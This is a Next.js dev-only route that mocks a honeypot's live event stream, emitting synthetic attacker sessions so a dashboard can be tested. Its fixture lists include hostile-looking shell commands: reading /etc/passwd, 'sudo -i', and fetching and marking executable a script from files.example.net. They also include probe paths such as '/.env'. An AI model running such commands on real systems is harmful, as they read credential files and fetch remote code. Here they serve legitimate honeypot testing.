import { NextRequest, NextResponse } from "next/server"
import type { GideonEvent } from "@/lib/types"
import { loadGeo } from "@/lib/server/geo"

/**
 * Local-dev stand-in for gideon's live event stream, so the relay can be exercised
 * without a honeypot. Answers only under `next dev` with DASHBOARD_DEV_MOCK_LIVE=1
 * (set in the gitignored .env.local); 404 otherwise, including in production builds.
 *
 * Point GIDEON_LIVE_EVENTS_URL at http://127.0.0.1:3000/api/dev/mock-live/<mode>:
 *   ok     synthetic events every 1–3 s, keepalive comments every 10 s
 *   busy   503 with Retry-After: 5 (gideon's 16-client cap)
 *   flaky  alternately 503 (Retry-After: 3) and a stream that drops after 10 s
 * The token must equal GIDEON_LIVE_EVENTS_TOKEN (Bearer header only, never in the URL),
 * else 401; any method but GET gets Next's 405, like gideon.
 */
const enabled = () => process.env.NODE_ENV === "development" && process.env.DASHBOARD_DEV_MOCK_LIVE === "1"
const MODES = new Set(["ok", "busy", "flaky"])
type Ctx = { params: Promise<{ mode: string }> }

const g = globalThis as unknown as { __mockLiveConnects?: number }

function authorized(req: NextRequest) {
  const token = process.env.GIDEON_LIVE_EVENTS_TOKEN ?? ""
  if (!token || req.nextUrl.search) return false // a token in the URL is rejected, as gideon does
  return req.headers.get("authorization") === `Bearer ${token}`
}

// Documentation-range addresses, used when the dev geo file has none.
const FALLBACK_IPS = ["192.0.2.44", "198.51.100.23", "203.0.113.77", "2001:db8::17"]
const SERVICES = [
  { Protocol: "SSH", Description: "SSH interactive", Handler: "" },
  { Protocol: "SSH", Description: "SSH interactive LLM", Handler: "LLMHoneypot" },
  { Protocol: "HTTP", Description: "WordPress 6.9.4", Handler: "" },
  { Protocol: "TELNET", Description: "TELNET interactive", Handler: "" },
  { Protocol: "FTP", Description: "FTP backup server", Handler: "" },
]
const FTP_COMMANDS = ["SYST", "PASV", "LIST /", "RETR /README.txt"]
const COMMANDS = ["uname -a", "cat /etc/passwd", "sudo -i", "wget http://files.example.net/x.sh", "chmod +x x.sh", "ls -la /tmp", "exit"]
const USERS = ["root", "admin", "ubuntu", "test"]
const PATHS = ["/wp-login.php", "/.env", "/xmlrpc.php", "/admin/"]
const pick = <T,>(a: readonly T[]) => a[Math.floor(Math.random() * a.length)]

function blank(): GideonEvent {
  return {
    DateTime: "", RemoteAddr: "", Protocol: "", Command: "", CommandOutput: "", Status: "Stateless", Msg: "", ID: "", Environ: "",
    User: "", Password: "", Client: "", Headers: "", Cookies: "", UserAgent: "", HostHTTPRequest: "", Body: "", HTTPMethod: "",
    RequestURI: "", Description: "", SourceIp: "", SourcePort: "", TLSServerName: "", Handler: "",
  }
}

/** One synthetic event, sometimes with a field the dashboard doesn't know yet (passed through as `extra`). */
function synthetic(ips: string[], n: number): Record<string, unknown> {
  const svc = pick(SERVICES)
  const ip = pick(ips)
  const e: GideonEvent & Record<string, unknown> = { ...blank(), ...svc, DateTime: new Date().toISOString(), SourceIp: ip, RemoteAddr: `${ip}:${40000 + n}`, SourcePort: String(40000 + n) }
  if (n % 8 === 7) {
    // Events about other events: an IP's details (no ID or protocol), a session's analysis.
    const about = n % 16 === 7
      ? { Protocol: "", Description: "", Handler: "", RemoteAddr: "", SourcePort: "", Msg: "IP enrichment", Enrichment: { ASN: 64500, ASOrg: "Example Network", ReverseDNS: ["host.example.net"], Reputation: [] } }
      : { ID: `live-${Math.floor(n / 4)}`, Msg: "Session analysis", Analysis: { Status: "ok", Summary: "Looked around the system.", Risk: "medium", Techniques: ["T1082"], Provider: "mock", Model: "mock-model" } }
    Object.assign(e, about)
  } else if (n % 6 === 5) {
    // A captured file: its own event, with the ID of the session it belongs to.
    const Artifact = {
      SHA256: n.toString(16).padStart(64, "0"), MD5: n.toString(16).padStart(32, "0"), Size: 1000 + n, MimeType: "text/x-shellscript",
      Source: svc.Protocol === "HTTP" ? "http_upload" : svc.Protocol === "FTP" ? "ftp_upload" : "inline_payload", Truncated: false, Stored: true,
    }
    Object.assign(e, { ID: `live-${Math.floor(n / 4)}`, Msg: "Artifact captured", Artifact })
  } else if (svc.Protocol === "HTTP") Object.assign(e, { HTTPMethod: pick(["GET", "POST"]), RequestURI: pick(PATHS), Msg: "HTTP New request", UserAgent: "DevProbe/0.1" })
  else {
    const step = n % 4
    e.ID = `live-${Math.floor(n / 4)}`
    if (svc.Protocol === "FTP") {
      if (step === 0) Object.assign(e, { Status: "Start", Msg: "New FTP Session" })
      else if (step === 3) Object.assign(e, { Status: "End", Msg: "End FTP Session", User: "anonymous" })
      else Object.assign(e, { Status: "Interaction", Msg: "FTP Session Interaction", User: "anonymous", Command: pick(FTP_COMMANDS), CommandOutput: "200 OK" })
    } else if (step === 0) Object.assign(e, { Status: "Start", Msg: "New SSH Login Attempt", User: pick(USERS), Password: "example" })
    else if (step === 3) Object.assign(e, { Status: "End", Msg: "End SSH Session" })
    else Object.assign(e, { Status: "Interaction", Msg: "New SSH Terminal Session", Command: pick(COMMANDS), CommandOutput: "ok" })
    if (e.Command.startsWith("wget ")) e.ArtifactURLs = [e.Command.slice(5)]
  }
  if (n % 7 === 0) e.SampleSha256 = "0".repeat(64) // a not-yet-known field
  return { level: "info", msg: "New Event", event: e }
}

export async function GET(req: NextRequest, { params }: Ctx) {
  if (!enabled()) return NextResponse.json({ error: "not found" }, { status: 404 })
  const { mode } = await params
  if (!MODES.has(mode)) return NextResponse.json({ error: "not found" }, { status: 404 })
  if (!authorized(req)) return new NextResponse("unauthorized\n", { status: 401 })
  const nth = (g.__mockLiveConnects = (g.__mockLiveConnects ?? 0) + 1)
  if (mode === "busy" || (mode === "flaky" && nth % 2 === 1)) {
    return new NextResponse("too many clients\n", { status: 503, headers: { "Retry-After": mode === "busy" ? "5" : "3" } })
  }

  const geo = await loadGeo()
  const ips = geo ? [...geo].filter(([, g]) => g.lat !== undefined).map(([ip]) => ip).slice(0, 40) : []
  const pool = ips.length ? ips : FALLBACK_IPS
  const enc = new TextEncoder()
  let stop = () => {}
  const stream = new ReadableStream<Uint8Array>({
    start(controller) {
      let n = 0
      let timer: ReturnType<typeof setTimeout>
      const tick = () => {
        try {
          controller.enqueue(enc.encode(`id: ${n}\ndata: ${JSON.stringify(synthetic(pool, n++))}\n\n`))
        } catch {
          return stop()
        }
        timer = setTimeout(tick, 1000 + Math.random() * 2000)
      }
      const keepalive = setInterval(() => {
        try {
          controller.enqueue(enc.encode(": keepalive\n\n"))
        } catch {
          stop()
        }
      }, 10_000)
      // flaky: the connection drops without a goodbye, like a network failure.
      const drop = mode === "flaky" ? setTimeout(() => controller.error(new Error("dropped")), 10_000) : undefined
      stop = () => {
        clearTimeout(timer)
        clearTimeout(drop)
        clearInterval(keepalive)
      }
      req.signal.addEventListener("abort", stop, { once: true })
      tick()
    },
    cancel() {
      stop()
    },
  })
  return new Response(stream, { headers: { "Content-Type": "text/event-stream", "Cache-Control": "no-cache, no-transform" } })
}
